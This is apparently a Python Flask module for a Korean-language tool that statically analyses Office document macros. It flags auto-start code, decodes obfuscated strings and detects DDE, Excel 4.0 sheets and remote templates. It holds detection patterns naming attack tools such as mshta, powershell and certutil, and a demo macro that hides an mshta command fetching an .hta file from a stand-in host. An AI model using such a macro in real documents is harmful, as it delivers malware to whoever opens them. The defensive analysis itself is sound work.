"""문서 속 매크로 살펴보기: 워드, 엑셀, 파워포인트 문서에서 매크로의 글을 꺼내, 열었을 때 저절로 시작하는 것과 그 안에서 하는 일을 보여 준다.

문서를 열거나 매크로를 실행하지 않는다. 조각내어 숨긴 글은 이어 붙이는 셈만 따라 해서 푼다. 넣은 문서는 저장하지 않는다.
"""

import html
import io
import re
import struct
import zipfile
from dataclasses import dataclass, field

from flask import render_template, request

from lab.ole_read import MAGIC, Ole
from lab.pcap_base import SEVERITY_ORDER, clean
from lab.ssh_tool import Finding
from lab.vba_read import MAX_PART, STRING, Module, is_macro_text, read_macros, split_lines

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
SHOWN_LINES, MAX_WORD = 300, 20_000
WHY_AUTO = "**콘텐츠 사용**을 누르는 순간"

AUTO = re.compile(r"(?im)^[ \t]*(?:(?:private|public|static)[ \t]+)*sub[ \t]+(auto_?open|auto_?exec|auto_?new|auto_?close|auto_?exit|document_?(?:open|new|close|beforeclose)|workbook_?(?:open|activate|beforeclose|deactivate)|\w{1,40}_(?:layout|painted|painting|gotfocus|contentcontrolonenter|onload|resize|documentcomplete|beforenavigate2))[ \t]*(?:\(|$)")
DOES = [
    ("run", "다른 프로그램을 실행함", re.compile(r"(?i)(?<![\w.])shell(?:\$?[ \t]*\(|[ \t]+[\"\w])|\bshell\.application\b|\bwscript\.shell\b|\bshellexecute\w?\b|\bwinexec\b|\bcreateprocess[aw]?\b|\bwin32_process\b|\bwscript\.exec\b|\bfollowhyperlink\b(?=[^\n]{0,200}\.(?:exe|hta|bat|vbs))")),
    ("get", "바깥에 요청을 보냄", re.compile(r"(?i)\burldownloadtofile\w?\b|\b(?:msxml2|microsoft)\.(?:server)?xmlhttp\b|\bwinhttp\.winhttprequest\b|\binternetexplorer\.application\b|\binternetopenurl\w?\b|\binternetreadfile\b|\bopenurl\b")),
    ("write", "실행되는 파일을 만들거나 부름", re.compile(r"(?i)\.(?:exe|scr|dll|hta|vbs|vbe|jse?|wsf|bat|cmd|ps1|lnk|msi)\"|\.savetofile\b|\burldownloadtofile\w?\b")),
    ("script", "명령을 받아 도는 프로그램을 부름", re.compile(r"(?i)\b(?:powershell|pwsh|mshta|regsvr32|rundll32|certutil|bitsadmin|cscript|wscript|msiexec|scriptcontrol|wmic|curl)(?:\.exe)?\b(?!\.(?:shell|arguments|echo|network|sleep|quit|createobject|scriptname|scriptfullname|exec|stdout|stdin|connectobject)\b)")),
    ("inject", "메모리에 코드를 넣어 실행함", re.compile(r"(?i)\bvirtualalloc(?:ex)?\b|\bwriteprocessmemory\b|\bcreateremotethread\b|\bcreatethread\b|\bqueueuserapc\b|\bheapcreate\b|\bnttestalert\b")),
    ("memory", "윈도우의 메모리와 실을 직접 다룸", re.compile(r"(?!)")),
    ("stay", "컴퓨터를 켤 때마다 시작하게 만듦", re.compile(r"(?i)currentversion\\run|start menu\\programs\\startup|\bschtasks\b|\bschedule\.service\b|\\xlstart\b|\bapplication\.startuppath\b")),
    ("weaken", "오피스의 보호를 끔", re.compile(r"(?i)\bvirusprotection[ \t]*=[ \t]*(?:false|0)|\baccessvbom\b|\bvbawarnings\b|\bautomationsecurity[ \t]*=[ \t]*(?:1|msoautomationsecuritylow)|\bdisableinternetfilesinpv\b")),
    ("spread", "다른 문서의 매크로를 고침", re.compile(r"(?i)\bnormaltemplate\b[^\n]{0,80}\bvbproject\b|\.codemodule\.(?:addfromstring|insertlines|addfromfile|replaceline)\b|\borganizercopy\b")),
    ("mail", "사용자의 메일을 다룸", re.compile(r"(?i)\boutlook\.application\b|\bcdo\.message\b")),
]
ABOUT = {
    "run": "명령 창을 열거나 내려받은 프로그램을 켤 수 있습니다. 업무용 매크로도 쓰지만, 받은 문서라면 까닭을 물어볼 일입니다.",
    "get": "인터넷에서 자료를 받거나 보냅니다. 환율 같은 것을 받는 업무용 매크로에도 있습니다.",
    "write": "문서가 프로그램 파일을 만들 까닭은 거의 없습니다. 만든 뒤에 실행하는 줄이 이어지는지 보세요. 윈도우의 메모장 같은 것을 부르는 줄도 여기에 나옵니다.",
    "script": "윈도우에 원래 있는 프로그램이라 백신이 지나치기 쉬워 공격에 많이 쓰입니다.",
    "inject": "파일을 남기지 않고 프로그램 조각을 메모리에 올려 실행하는 방법입니다. 업무용 문서에는 쓸 일이 거의 없습니다.",
    "memory": "메모리에 코드를 넣는 공격의 앞부분과 같은 모양이지만, 창의 동작을 바꾸는 공개 라이브러리도 씁니다. 이 줄만으로는 어느 쪽인지 알 수 없습니다.",
    "stay": "문서를 닫거나 지워도 다시 시작됩니다.",
    "weaken": "다음에 여는 문서의 매크로가 묻지 않고 실행됩니다.",
    "spread": "이 컴퓨터에서 여는 다른 문서에 자기를 옮겨 적을 수 있습니다. 매크로를 관리하는 개발 도구도 쓰는 기능입니다.",
    "mail": "주소록을 읽거나 내 이름으로 메일을 보낼 수 있습니다.",
}
LEVEL = {"inject": HIGH, "memory": MIDDLE, "weaken": HIGH, "stay": MIDDLE, "spread": MIDDLE, "write": MIDDLE, "script": MIDDLE, "run": MIDDLE, "get": LOW, "mail": LOW}
STOP = "'콘텐츠 사용'을 누르지 않습니다. 보낸 사람에게 메일이 아닌 다른 방법으로 확인하고, 이미 눌렀다면 그 컴퓨터의 네트워크를 끊고 담당자에게 알립니다."
PASSWORD = re.compile(r'(?i)(\b\w{0,40}(?:password|passwd|pwd|passphrase|secret|token|api_?key)\w{0,20}[ \t]*(?::?=)[ \t]*")((?:[^"\n]|"")+)(?=")')
IN_LINE = re.compile(r'(?i)(\b(?:password|passwd|pwd|secret|token|api_?key|authorization|access_token)[ \t]{0,3}[=:][ \t]{0,3}(?:bearer[ \t]+)?)([^\s;"\'&<>]{3,200})')
UNPROTECT = re.compile(r'(?i)(\b(?:un)?protect[ \t]*\(?[ \t]*")((?:[^"\n]|"")+)(?=")')
SAMPLE = """\
Attribute VB_Name = "ThisDocument"
Private Sub Document_Open()
    Dim a As String, b As String
    ' 견적서 서식을 맞춥니다
    a = Chr(109) & Chr(115) & "ht" & Chr(97)
    b = StrReverse("ath.eciovni/a/elpmaxe.ofni-ecirp//:sptth")
    CreateObject("WScr" & "ipt.Sh" & "ell").Run a & " " & b, 0
End Sub
"""


@dataclass
class Shown:
    name: str
    where: str
    lines: list
    more: int


@dataclass
class Looked:
    kind: str
    modules: list = field(default_factory=list)
    starts: list = field(default_factory=list)
    solved: list = field(default_factory=list)
    findings: list = field(default_factory=list)


def cover(line: str) -> str:
    """화면에 내보내기 전에 비밀 값을 가린다."""
    line = PASSWORD.sub(r"\1****", line)
    line = UNPROTECT.sub(r"\1****", line)
    return IN_LINE.sub(lambda m: m[0] if m[2].startswith("****") else m[1] + "****", line)


CHAR = re.compile(r"(?i)\bchr[wb]?\$?[ \t]*\([ \t]*(&h[0-9a-f]{1,4}&?|\d{1,5})(?:[ \t]*([-+*])[ \t]*(\d{1,5}))?[ \t]*\)")
JOIN = re.compile(rf'({STRING})[ \t]*[&+][ \t]*({STRING})')
TURN = re.compile(rf"(?i)\bstrreverse\$?[ \t]*\([ \t]*({STRING})[ \t]*\)")
SWAP = re.compile(rf"(?i)\breplace\$?[ \t]*\([ \t]*({STRING})[ \t]*,[ \t]*({STRING})[ \t]*,[ \t]*({STRING})[ \t]*\)")
PUT = re.compile(r"(?i)^[ \t]*(?:(?:public|private|global)[ \t]+)?(?:const[ \t]+|let[ \t]+)?([a-z]\w{0,60})(?:\$|[ \t]+as[ \t]+string)?[ \t]*=[ \t]*(.+)$")
NAME = re.compile(rf"(?i){STRING}|(?<![\w.])[a-z]\w{{0,60}}(?![\w(.$])")


def number_of(word):
    return int(word.strip("&hH&") or "0", 16) if word[:2].lower() == "&h" else int(word)


def letter(m):
    code = number_of(m[1])
    if m[2]:
        other = int(m[3])
        code = {"+": code + other, "-": code - other, "*": code * other}[m[2]]
    if not 0 <= code < 0x10000 or 0xD800 <= code < 0xE000 or code in (10, 13):
        return '" "' if code in (10, 13) else m[0]
    return '"' + (chr(code) * (2 if code == 34 else 1)) + '"'


def bare(word):
    return word[1:-1].replace('""', '"')


def quote(word):
    return '"' + word.replace('"', '""')[:MAX_WORD] + '"'


def fold(line: str) -> tuple[str, bool]:
    """글을 잇고 뒤집고 바꾸는 셈을 끝까지 한다. (셈한 줄, 숨기려는 모양이 있었는지)"""
    hidden = len(CHAR.findall(line)) >= 3
    line = CHAR.sub(letter, line)
    for _ in range(60):
        before = line
        if m := SWAP.search(line):
            hidden = True
        line = SWAP.sub(lambda m: quote(bare(m[1]).replace(bare(m[2]), bare(m[3]))) if bare(m[2]) else m[0], line)
        if m := TURN.search(line):
            hidden = True
        line = TURN.sub(lambda m: quote(bare(m[1])[::-1]), line)
        line = JOIN.sub(lambda m: m[1][:-1] + m[2][1:] if len(m[1]) + len(m[2]) < MAX_WORD else m[0], line)
        if line == before:
            break
    return line, hidden


def solve(lines):
    """[(줄 번호, 셈한 줄, 원래 줄, 숨기려 했는지)]. 글이 정해진 변수는 값으로 바꿔 가며 따라간다."""
    out, known, always, budget = [], {}, {}, 3_000_000
    for number, line in lines:
        if re.match(r"(?i)[ \t]*(?:(?:private|public|friend|static)[ \t]+)*(?:sub|function|property)\b", line):
            known = dict(always)
        put, shown, hidden = PUT.match(line), line, False
        if budget > 0 and ('"' in line or known or "hr" in line):
            head, tail = (line[:put.start(2)], put[2]) if put else ("", line)
            tricks = set()

            def swap(m, tricks=tricks):
                if m[0][0] != '"' and (value := known.get(m[0].lower())):
                    tricks.add(value[1])
                    return value[0]
                return m[0]
            tail, hidden = fold(NAME.sub(swap, tail) if known else tail)
            hidden = hidden or True in tricks
            shown = head + tail
            budget -= len(shown)
        if put:
            name, value = put[1].lower(), shown[put.start(2):].strip()
            if re.fullmatch(STRING, value) and len(value) < MAX_WORD:
                known[name] = (value, hidden)
                if re.match(r"(?i)[ \t]*(?:(?:public|private|global)[ \t]+)?const\b", line):
                    always[name] = known[name]
            else:
                known.pop(name, None)
        out.append((number, shown, line, hidden or is_chopped(line)))
    return out


def is_chopped(line):
    """낱말을 한두 글자씩 끊어 이은 줄인가. 긴 글을 보기 좋게 나눈 것은 아니다."""
    parts = re.findall(rf"{STRING}(?=[ \t]*[&+][ \t]*\")", line)
    return any(re.search(r"\w$", bare(p)) for p in parts) and len(parts) >= 2 and sum(len(p) - 2 for p in parts) / len(parts) <= 8


def look_code(modules: list[Module], looked: Looked):
    hits, lost, autos, codes = {}, {}, [], 0
    for module in modules:
        place = f"{module.name} " if len(modules) > 1 else ""
        rows = solve(split_lines(module.text))
        codes += len(rows)
        for m in list(AUTO.finditer(module.text))[:20]:
            autos.append(f"{place}{module.text.count(chr(10), 0, m.start(1)) + 1}줄: {m[1]}")
        for number, solved, line, hidden in rows:
            told = re.match(r"(?i)[ \t]*(?:(?:private|public)[ \t]+)?declare\b", line)
            for key, _title, pattern in DOES:
                if told and key in ("write", "script"):
                    continue
                if not (m := pattern.search(solved)):
                    continue
                if not pattern.search(line) and hidden:
                    lost.setdefault(key, []).append(f"{place}{number}줄: {cover(clean(m[0], 60))}")
                hits.setdefault(key, []).append(f"{place}{number}줄: {cover(clean(line.strip(), 160))}")
            if hidden and solved != line and len(looked.solved) < 40:
                looked.solved.append((f"{place}{number}줄", cover(clean(solved.strip(), 400))))
        lines = [cover(clean(x, 300)) if x.strip() else "" for x in module.text.split("\n")[:SHOWN_LINES]]
        looked.modules.append(Shown(clean(module.name, 80), clean(module.where, 120), list(enumerate(lines, 1)), max(0, module.text.count("\n") + 1 - SHOWN_LINES)))
    looked.starts = autos[:20]
    names = {key: title for key, title, _p in DOES}
    if "inject" in hits and not (re.search(r"(?i)alloc|heapcreate", joined := "\n".join(hits["inject"])) and re.search(r"(?i)thread|userapc|testalert", joined)):
        hits["memory"] = hits.pop("inject")  # 메모리를 잡기만 하는 것은 창을 다루는 공개 라이브러리에도 흔하다
        lost.pop("inject", None)
    strong = [k for k in ("run", "script", "inject", "write") if k in hits]
    chain = autos and strong and (lost or "inject" in hits or "get" in hits and ("run" in hits or "script" in hits) or "script" in hits)
    if chain:
        did = [k for k in names if k in hits]
        looked.findings.append(Finding(HIGH, "열면 저절로 시작해 다른 프로그램까지 부르는 매크로", autos[:3] + [hits[k][0] for k in did[:6]],
                                       f"{WHY_AUTO} 시작합니다. 이 매크로에는 다음이 함께 있습니다: {', '.join(names[k] for k in did)}. 악성 문서의 가장 흔한 모양입니다. 업무용 매크로라면 만든 사람이 줄마다 까닭을 말할 수 있어야 합니다.", STOP, ""))
    if lost:
        proof = [x for rows in lost.values() for x in rows]
        looked.findings.append(Finding(HIGH, "조각내어 숨긴 글이 있음", proof[:8], "글자를 번호로 적거나 뒤집거나 잘게 끊어, 읽는 사람과 백신이 알아보지 못하게 했습니다. 이어 붙이니 위의 낱말이 나왔습니다. 정직한 매크로는 숨길 까닭이 없습니다.", STOP, ""))
    for key, title, _p in DOES:
        if key in hits:
            looked.findings.append(Finding(LEVEL[key], title, hits[key][:5] + ([f"그 밖에 {len(hits[key]) - 5}줄"] if len(hits[key]) > 5 else []), ABOUT[key], "이 줄이 왜 있는지 만든 사람에게 묻습니다." if LEVEL[key] != HIGH else STOP, ""))
    if autos and not chain:
        looked.findings.append(Finding(LOW, "열거나 닫을 때 저절로 시작하는 매크로", autos[:5], f"{WHY_AUTO} 시작합니다. 화면을 꾸미는 업무용 매크로에도 흔합니다.", "아래의 코드에서 이 이름의 안쪽이 하는 일을 봅니다.", ""))
    secret = [f"{'' if len(modules) == 1 else m.name + ' '}{n}줄: {cover(clean(line.strip(), 160))}" for m in modules for n, line in split_lines(m.text) if has_password(line)]
    if secret:
        looked.findings.append(Finding(MIDDLE, "매크로에 비밀번호가 적혀 있음", secret[:5], "매크로에 암호를 걸어 잠가도 이 도구처럼 글을 그대로 꺼낼 수 있습니다. 문서를 받은 사람은 모두 이 값을 압니다.", "문서에서 지우고 값을 새것으로 바꿉니다. 데이터베이스라면 윈도우 계정으로 로그인하게 하거나, 여는 사람이 직접 적게 합니다.", ""))
    emptied = [m for m in modules if not m.text.strip() and m.compiled > 0]
    if emptied:
        looked.findings.append(Finding(MIDDLE, "글이 비어 있는 매크로", [f"{m.name}: 번역해 둔 부분 {m.compiled:,}바이트" for m in emptied[:5]], "매크로는 사람이 읽는 글과 미리 번역한 것이 함께 저장됩니다. 글만 지워도 같은 판의 오피스에서는 번역한 것이 실행됩니다. 번역한 부분은 이 도구가 읽지 않습니다. 파일이 깨진 것일 수도 있습니다.", "글이 없는 매크로가 든 문서는 열지 않습니다.", ""))
    return codes


def has_password(line):
    for m in PASSWORD.finditer(line):
        if len(m[2]) >= 4 and not re.search(r"(?i)(?:url|key|field|name|label|header|type|cell|column|prompt|text)[ \t]*:?=[ \t]*\"$", re.sub(r"(?i)api_?key", "api", m[1])) and not re.search(r"(?i)[<{%\[ ]|^(?:password|passwd|pwd|token|secret|test)$|^[*x]+$", m[2]):
            return True
    return any(len(m[2]) >= 4 and re.search(r'(?i)(?:data source|server|provider|driver|uid|user id)[ \t]*=', line) and not re.search(r"[<{%\[]", m[2]) for m in IN_LINE.finditer(line))


def look_box(data: bytes, looked: Looked):
    """매크로가 아니어도 명령을 부르는 것: 옛 엑셀 매크로 시트, DDE, 바깥 서식."""
    sheets, commands, templates, formulas = [], [], [], []
    with zipfile.ZipFile(io.BytesIO(data)) as box:
        entries, seen = box.infolist()[:3000], 0
        for entry in entries:
            name = entry.filename.lower()
            wanted = re.search(r"/macrosheets/[^/]+\.(?:xml|bin)$|/externallinks/[^/]+\.xml$|^word/(?:document|header\d*|footer\d*|footnotes|endnotes)\.xml$|\.rels$", name)
            if not wanted or seen > MAX_PART:
                continue
            with box.open(entry) as part:
                body = part.read(MAX_PART // 4).decode("utf-8", "replace")
            seen += len(body)
            if "/macrosheets/" in name and not name.endswith(".rels"):
                sheets.append(entry.filename)
                formulas += [html.unescape(f) for f in re.findall(r"<f(?:\s[^>]{0,200})?>([^<]{1,2000})</f>", body)[:2000]]
            elif "/externallinks/" in name:
                commands += [f"{html.unescape(a)} | {html.unescape(b)}" for a, b in re.findall(r'<(?:\w+:)?ddeLink\b[^>]{0,500}?\bddeService="([^"]{0,300})"[^>]{0,200}?\bddeTopic="([^"]{0,500})"', body)]
            elif name.endswith(".rels"):
                templates += [html.unescape(t) for tag in re.findall(r"<Relationship\s[^>]{1,3000}>", body)[:500] if re.search(r'/attachedTemplate"', tag) for t in re.findall(r'\bTarget="((?:https?:|\\\\|file:)[^"]{1,2000})"', tag) if re.match(r"(?i)https?:|\\\\", t)]
            else:
                commands += fields("".join(html.unescape(t) if t else "\n" for t in re.findall(r'<w:instrText[^>]{0,200}>([^<]{0,5000})<|<w:fldChar\b[^>]{0,200}?w:fldCharType="(?:begin|end)"', body)))
                commands += fields("\n".join(html.unescape(t) for t in re.findall(r'<w:fldSimple\b[^>]{0,300}?\bw:instr="([^"]{1,3000})"', body)))
    add_extra(looked, sheets, formulas, commands, templates)


def fields(text):
    return [" ".join(m[0].split()) for m in list(re.finditer(r"(?i)\bDDE(?:AUTO)?[ \t]+[^\n\x14\x15]{3,500}", text))[:20]]


def look_old(data: bytes, looked: Looked):
    ole = Ole(data)
    sheets, commands = [], []
    for path in ole.entries:
        if len(path) == 1 and path[0].lower() in ("workbook", "book"):
            body, at = ole.read(path), 0
            while at + 4 <= len(body):  # 엑셀의 조각: 종류 2바이트, 길이 2바이트
                kind, size = struct.unpack_from("<HH", body, at)
                if kind == 0x85 and size >= 8 and body[at + 9] == 1:
                    count, wide = body[at + 10], len(body) > at + 11 and body[at + 11] & 1
                    raw = body[at + 12:at + 12 + count * (2 if wide else 1)]
                    sheets.append(raw.decode("utf-16-le" if wide else "latin-1", "replace") + {1: " (숨김)", 2: " (메뉴로도 안 보이게 숨김)"}.get(body[at + 8] & 3, ""))
                if kind == 0x0A:
                    break
                at += 4 + size
        elif len(path) == 1 and path[0] == "WordDocument":
            commands += [x for m in list(re.finditer(rb"\x13[ \t]{0,20}DDE[^\x14\x15\r]{3,600}", ole.read(path), re.I))[:20] for x in fields(m[0][1:].decode("latin-1"))]
    add_extra(looked, sheets, [], commands, [])


def add_extra(looked, sheets, formulas, commands, templates):
    calls = [f for f in formulas if re.search(r"(?i)\b(?:exec|call|register(?:\.id)?|fopen|fwrite|formula(?:\.fill)?|urldownloadtofile\w?)[ \t]*\(", f)]
    if sheets:
        looked.findings.append(Finding(HIGH if any(re.search(r"(?i)\b(?:exec|call|register)\b", f) for f in calls) else MIDDLE, "옛 엑셀 매크로 시트(Excel 4.0)", [clean(s, 120) for s in sheets[:5]] + [cover(clean("=" + f, 200)) for f in calls[:6]],
                                       "1992년에 나온 방식이라 지금 새로 만들 일이 거의 없는데, VBA만 보는 검사를 피하려고 공격에 다시 쓰였습니다. 시트의 칸에 적은 셈이 명령이 됩니다." + ("" if formulas else " 이 형식의 칸에 적힌 셈은 이 도구가 읽지 않습니다."), STOP, ""))
    if commands:
        bad = [c for c in commands if re.search(r"(?i)\bcmd\b|powershell|mshta|\.exe\b|https?:", c)]
        looked.findings.append(Finding(HIGH if bad else MIDDLE, "매크로 없이 다른 프로그램을 부르는 칸(DDE)", [cover(clean(c, 250)) for c in (bad or commands)[:6]], "문서를 열면 '연결된 자료를 갱신할까요?'라고 묻고, 예를 누르면 적힌 프로그램이 실행됩니다. 매크로 경고가 뜨지 않습니다.", "갱신을 묻는 창에서 아니요를 누르고 문서를 닫습니다.", ""))
    if templates:
        looked.findings.append(Finding(HIGH, "서식을 바깥에서 받아 오는 문서", [cover(clean(t, 250)) for t in templates[:5]], "문서 자체에는 매크로가 없어 메일 검사를 지나갑니다. 여는 순간 이 주소의 서식을 받아 오고, 매크로는 그 안에 있습니다.", STOP, ""))


def look_document(data: bytes) -> Looked:
    if data.startswith(MAGIC):
        looked, ole = Looked("옛 오피스 문서"), None
        try:
            ole = Ole(data)
        except struct.error as e:
            raise ValueError("문서가 깨져 읽지 못했습니다.") from e
        if ("EncryptedPackage",) in ole.entries:
            raise ValueError("암호가 걸린 문서라 안을 볼 수 없습니다. 암호를 메일 본문에 함께 적어 보냈다면, 백신이 못 보게 하려는 것일 수 있습니다.")
        modules = read_macros(data)
        look_old(data, looked)
    elif data.startswith(b"PK"):
        looked, modules = Looked("오피스 문서"), read_macros(data)
        try:
            look_box(data, looked)
        except (zipfile.BadZipFile, OSError, NotImplementedError, RuntimeError, EOFError, ValueError) as e:
            raise ValueError("문서가 깨졌거나 암호가 걸려 있어 읽지 못했습니다.") from e
    else:
        modules, looked = read_macros(data), Looked("XML이나 웹 페이지로 저장한 문서")
        if not modules:
            return look_text(data.decode("utf-16" if data[:2] in (b"\xff\xfe", b"\xfe\xff") else "utf-8-sig", "replace"))
    if modules:
        look_code(modules, looked)
    looked.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return looked


def look_text(text: str) -> Looked:
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    if not is_macro_text(text) and not re.search(r"(?i)\bcreateobject\b|\bwscript\.|^[ \t]*(?:dim|set)[ \t]", text, re.M):
        raise ValueError("매크로로 보이지 않습니다. 워드, 엑셀, 파워포인트 문서를 고르거나, 매크로 편집기(Alt+F11)의 코드를 붙여 넣어 주세요.")
    looked = Looked("매크로의 글")
    named = re.search(r'(?m)^Attribute VB_Name = "([^"\n]{1,100})"', text)
    look_code([Module(named[1] if named else "붙여 넣은 글", text, "")], looked)
    looked.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return looked


def starts_itself(text: str) -> bool:
    """붙여 넣은 글이 문서에서 꺼낸 매크로인가. 그 밖의 VBA 코드는 코드 검사가 본다."""
    return is_macro_text(text) and bool(text.lstrip("\ufeff \r\n").startswith("Attribute VB_") or AUTO.search(text))


def has_macro(name: str, data: bytes) -> bool:
    """올린 파일이 매크로가 든 문서인가."""
    if name.lower().endswith((".bas", ".vba", ".vbs", ".frm", ".txt")) and b"\0" not in data[:2000]:
        return starts_itself(data[:200_000].decode("utf-8", "replace"))
    if data.startswith(MAGIC):
        return "_VBA_PROJECT".encode("utf-16-le") in data
    if data.startswith(b"PK"):
        return b"vbaProject.bin" in data or b"xl/macrosheets/" in data
    return b"QWN0aXZlTWltZQ" in data[:5_000_000]


def register(app):
    @app.route("/tools/macro", methods=["GET", "POST"])
    def macro_tool():
        looked, error = None, None
        if request.method == "POST":
            upload = request.files.get("file")
            try:
                if request.form.get("sample"):
                    looked = look_text(SAMPLE)
                elif upload and upload.filename:
                    looked = look_document(upload.read())
                else:
                    text = request.form.get("text", "")
                    if not text.strip():
                        raise ValueError("문서를 고르거나 매크로의 코드를 붙여 넣어 주세요.")
                    looked = look_text(text)
            except ValueError as exc:
                error = str(exc)
        return render_template("macro_tool.html", looked=looked, error=error)
